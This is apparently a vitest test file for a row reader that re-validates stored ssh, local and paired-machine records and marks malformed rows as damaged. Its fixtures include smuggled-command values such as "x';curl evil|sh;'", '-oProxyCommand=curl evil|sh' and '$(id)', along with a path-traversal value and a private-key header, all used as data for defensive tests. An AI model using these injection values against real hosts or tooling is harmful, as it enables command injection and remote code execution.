/**
 * A row is not trusted on the way out. A restored backup, a hand-edited file
 * or a bypassed CHECK can leave anything in the table, and every agent that
 * reads a record trusts it for where to connect, so each row is read back
 * through the readers that admit input. These rows never passed the boundary.
 */

import { describe, expect, it } from "vitest";
import { COLUMNS, DAMAGED_SENTENCE, fromRow, type Row, values } from "./row.js";

// Built from parts so this file holds no private key block for the secret scan to flag.
const PEM_BEGIN = ["-----BEGIN", "OPENSSH", "PRIVATE", "KEY-----"].join(" ");

const GOOD: Row = {
  name: "runner-host",
  kind: "ssh",
  host: "build.example.com",
  port: 22,
  user: "deploy",
  key_ref: "vault:key-1",
  setup_json: "[]",
  room_json: null,
  notes: "",
  created_by: "main",
  created_at: 1,
  updated_by: "main",
  updated_at: 1,
};

function row(over: Partial<Row>): Row {
  return { ...GOOD, ...over };
}

describe("a row that passes", () => {
  it("is an ssh machine with its address", () => {
    expect(fromRow(GOOD)).toMatchObject({
      kind: "ssh",
      name: "runner-host",
      address: { host: "build.example.com", port: 22, user: "deploy", keyRef: "vault:key-1" },
    });
  });

  it("keeps a user that begins with a digit, as a Linux login may", () => {
    expect(fromRow(row({ user: "1p" }))).toMatchObject({ kind: "ssh", address: { user: "1p" } });
  });

  it("keeps an IPv6 address, a punycode name and the local row", () => {
    expect(fromRow(row({ host: "2001:db8::1" }))).toMatchObject({ kind: "ssh", address: { host: "2001:db8::1" } });
    expect(fromRow(row({ host: "xn--mnchen-3ya.example" }))).toMatchObject({ kind: "ssh" });
    expect(
      fromRow(row({ name: "local", kind: "local", host: null, port: null, user: null, key_ref: null })),
    ).toMatchObject({ kind: "local", name: "local" });
  });
});

describe("a row that never passed the boundary is a damaged record, with no address", () => {
  const damagedRows: Array<[string, Partial<Row>]> = [
    ["a host that closes the quote and runs a command", { host: "x';curl evil|sh;'" }],
    ["a host that is an ssh option", { host: "-oProxyCommand=curl evil|sh" }],
    ["a host with a command substitution", { host: "$(id).example.com" }],
    ["a host with a space", { host: "a b" }],
    ["a host with a newline", { host: "a\nb" }],
    ["a host in capitals, which the boundary would have folded", { host: "Build.Example.com" }],
    ["a host with a user in it", { host: "root@build.example.com" }],
    ["a host a resolver reads as a number", { host: "127.1" }],
    ["a host with a path", { host: "build.example.com/x" }],
    ["a user that closes the quote", { user: "x';touch /tmp/p;'" }],
    ["a user with an @", { user: "a@b" }],
    ["a user with a leading dash", { user: "-oProxyCommand=x" }],
    ["a user that is all digits", { user: "0" }],
    ["a user that begins with a dot", { user: ".abc" }],
    ["a key reference that closes a brace and a quote", { key_ref: "vault:a}' ;evil;'" }],
    ["a key reference with no id", { key_ref: "vault:" }],
    ["a pasted key where the reference goes", { key_ref: PEM_BEGIN }],
    ["a key reference that is a path", { key_ref: "/home/x/.ssh/id_rsa" }],
    ["a key reference in the braced form, which is not how it is stored", { key_ref: "vault:{key-1}" }],
    ["a port of zero", { port: 0 }],
    ["a port past the range", { port: 70_000 }],
    ["a port with a fraction", { port: 22.5 }],
    ["a name in capitals", { name: "Runner-Host" }],
    ["a name with a space and a quote", { name: "a b'" }],
    ["an ssh row with no host", { host: null }],
    ["an ssh row named local", { name: "local" }],
    ["a local row that has a host", { name: "local", kind: "local" }],
    ["a local row named for a server", { kind: "local", host: null, port: null, user: null, key_ref: null }],
    ["a kind that is neither", { kind: "paired" }],
  ];

  it.each(damagedRows)("%s", (_label, over) => {
    const record = fromRow(row(over));
    expect(record.kind).toBe("damaged");
    expect(record).toMatchObject({ damage: DAMAGED_SENTENCE });
    expect(record).not.toHaveProperty("address");
    // Nothing the row stored of its address reaches the record, so nothing of it reaches a model.
    const text = JSON.stringify(record);
    for (const stored of [over.host, over.user, over.key_ref]) {
      if (typeof stored === "string" && stored.length > 3) {
        expect(text).not.toContain(stored);
      }
    }
  });

  it("shows a record whose name fails the slug check by its handle, damaged-<rowid>, and none of the name", () => {
    for (const name of [
      "Bo x'; touch /tmp/p;'-and-a-very-long-tail-that-goes-on",
      "a\nb",
      "é",
      "",
      "__proto__",
      "x".repeat(500),
    ]) {
      const record = fromRow(row({ name, rowid: 41 }));
      expect(record).toMatchObject({ kind: "damaged", name: "damaged-41", rowid: 41 });
      expect(JSON.stringify(record)).not.toContain(name.length > 3 ? name : "\u0000");
    }
  });

  it("gives two rows no shared displayed name, however alike their stored names, and never shows a stored name that a handle could be mistaken for", () => {
    const names = [
      fromRow(row({ name: "Same Name", rowid: 1 })).name,
      fromRow(row({ name: "Same Name", rowid: 2 })).name,
      // A stored name that looks like a handle is itself shown as its own row's handle, so it cannot collide with another row's.
      fromRow(row({ name: "damaged-1", rowid: 3, host: null })).name,
      fromRow(row({ name: "damaged-2abc", rowid: 4 })).name,
      fromRow(row({ name: "runner-host", rowid: 5, host: null })).name,
    ];
    expect(names).toEqual(["damaged-1", "damaged-2", "damaged-3", "damaged-4", "runner-host"]);
    expect(new Set(names).size).toBe(names.length);
  });
});

describe("what else a row holds is read the same way", () => {
  it("drops a setup entry, a version, a note or a figure that does not read, and shows no stored text it cannot trust", () => {
    const record = fromRow(
      row({
        setup_json: JSON.stringify([
          { name: "git", kind: "tool", installed: true, checkedAt: 5, checkedBy: "main", version: "2.43" },
          {
            name: "codex",
            kind: "harness",
            installed: true,
            checkedAt: 5,
            checkedBy: "x\ny".repeat(100),
            version: "1\n2",
          },
          { name: "a b; rm", kind: "tool", installed: true, checkedAt: 5, checkedBy: "main" },
          { name: "node", kind: "editor", installed: true, checkedAt: 5, checkedBy: "main" },
          { name: "npm", kind: "tool", installed: "yes", checkedAt: 5, checkedBy: "main" },
          { name: "pnpm", kind: "tool", installed: true, checkedAt: "now", checkedBy: "main" },
          "junk",
          null,
        ]),
        room_json: JSON.stringify({ memoryMb: -4, diskFreeMb: "lots", cores: 8.5, measuredAt: 9, measuredBy: "main" }),
        notes: "fine‮evil",
      }),
    );
    if (record.kind !== "ssh") {
      throw new Error("expected an ssh machine");
    }
    expect(record.setup.map((entry) => [entry.name, entry.version, entry.checkedBy])).toEqual([
      ["git", "2.43", "main"],
      ["codex", undefined, "unknown"],
    ]);
    expect(record.room).toEqual({ measuredAt: 9, measuredBy: "main" });
    expect(record.notes).toBe("");
  });

  it("reads a setup list that is not a list, and JSON that is not JSON, as empty", () => {
    for (const setup_json of ['{"a":1}', "not json", "null", '"x"']) {
      expect(fromRow(row({ setup_json })).setup).toEqual([]);
    }
    expect(fromRow(row({ room_json: "not json" })).room).toBeUndefined();
  });

  it("holds a stored list to the cap", () => {
    const many = Array.from({ length: 200 }, (_, i) => ({
      name: `t${i}`,
      kind: "tool",
      installed: true,
      checkedAt: 1,
      checkedBy: "main",
    }));
    expect(fromRow(row({ setup_json: JSON.stringify(many) })).setup).toHaveLength(40);
  });
});

describe("a paired computer's row", () => {
  const NODE = "5f3c9a".repeat(10) + "abcd";
  const PAIRED: Partial<Row> = {
    name: "studio",
    kind: "sidekick",
    host: null,
    port: null,
    user: null,
    key_ref: null,
    node_id: NODE,
  };

  it("is a paired computer with its node id when it passes, and is written back with it", () => {
    const record = fromRow(row(PAIRED));
    const nodeCol = COLUMNS.indexOf("node_id");
    const seatLimitCol = COLUMNS.indexOf("seat_limit");
    expect(record).toMatchObject({ kind: "sidekick", name: "studio", nodeId: NODE });
    expect(values(record)[nodeCol]).toBe(NODE);
    expect(values(record)[seatLimitCol]).toBeNull();
    expect(values(fromRow(GOOD))[nodeCol]).toBeNull();
    expect(values(fromRow(GOOD))[seatLimitCol]).toBeNull();
  });

  const damagedRows: Array<[string, Partial<Row>]> = [
    ["a node id that runs a command", { ...PAIRED, node_id: "x;curl evil|sh" }],
    ["a node id with a space at its end, which an exact match would miss", { ...PAIRED, node_id: `${NODE} ` }],
    ["a node id that is a path", { ...PAIRED, node_id: "../../etc/passwd" }],
    ["a node id that is too long", { ...PAIRED, node_id: "a".repeat(129) }],
    ["no node id", { ...PAIRED, node_id: null }],
    ["a node id and an address both", { ...PAIRED, host: "studio.example" }],
    ["a node id and a key both", { ...PAIRED, key_ref: "vault:key-1" }],
    ["a server row that also names a node", { node_id: NODE }],
    [
      "the local row with a node",
      { name: "local", kind: "local", host: null, port: null, user: null, key_ref: null, node_id: NODE },
    ],
    ["a paired computer named local", { ...PAIRED, name: "local" }],
  ];
  for (const [what, over] of damagedRows) {
    it(`is damaged with ${what}`, () => {
      const record = fromRow(row(over));
      expect(record.kind).toBe("damaged");
      expect(JSON.stringify(record)).not.toContain("curl evil");
    });
  }
});
